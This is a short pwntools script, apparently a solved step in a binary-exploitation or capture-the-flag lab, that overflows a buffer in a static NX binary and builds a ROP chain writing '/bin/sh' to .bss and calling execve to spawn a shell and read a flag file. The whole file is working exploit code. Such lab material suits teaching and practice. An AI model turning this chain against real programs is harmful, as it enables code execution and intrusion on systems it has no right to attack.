"""06 ROP chain: static binary, NX, no win(): chain gadgets into execve("/bin/sh", 0, 0)."""
from common import start, chall, step, show, done, find_flag, buffer_offset, protections
from pwn import ROP

elf, path, _ = chall("06")
show("protections", protections(elf))
off = buffer_offset(path)
show("offset", off)
step('No "/bin/sh" string in the binary: first read() it into writable memory (.bss), then execve it')
binsh = elf.bss(0x100)
show("writable address for the string", hex(binsh))
step("Let pwntools find pop rdi / pop rsi / pop rdx / pop rax / syscall gadgets")
rop = ROP(elf)
rop.read(0, binsh, 8)
rop.execve(binsh, 0, 0)
print(rop.dump())
payload = b"A" * off + rop.chain()
_, io = start("06")
io.sendafter(b"can:\n", payload)
io.send(b"/bin/sh\x00")               # consumed by the read() in the chain
io.sendline(b"cat flag.txt; exit")
out = io.recvall(timeout=3)
show("shell output", out)
done(find_flag(out))
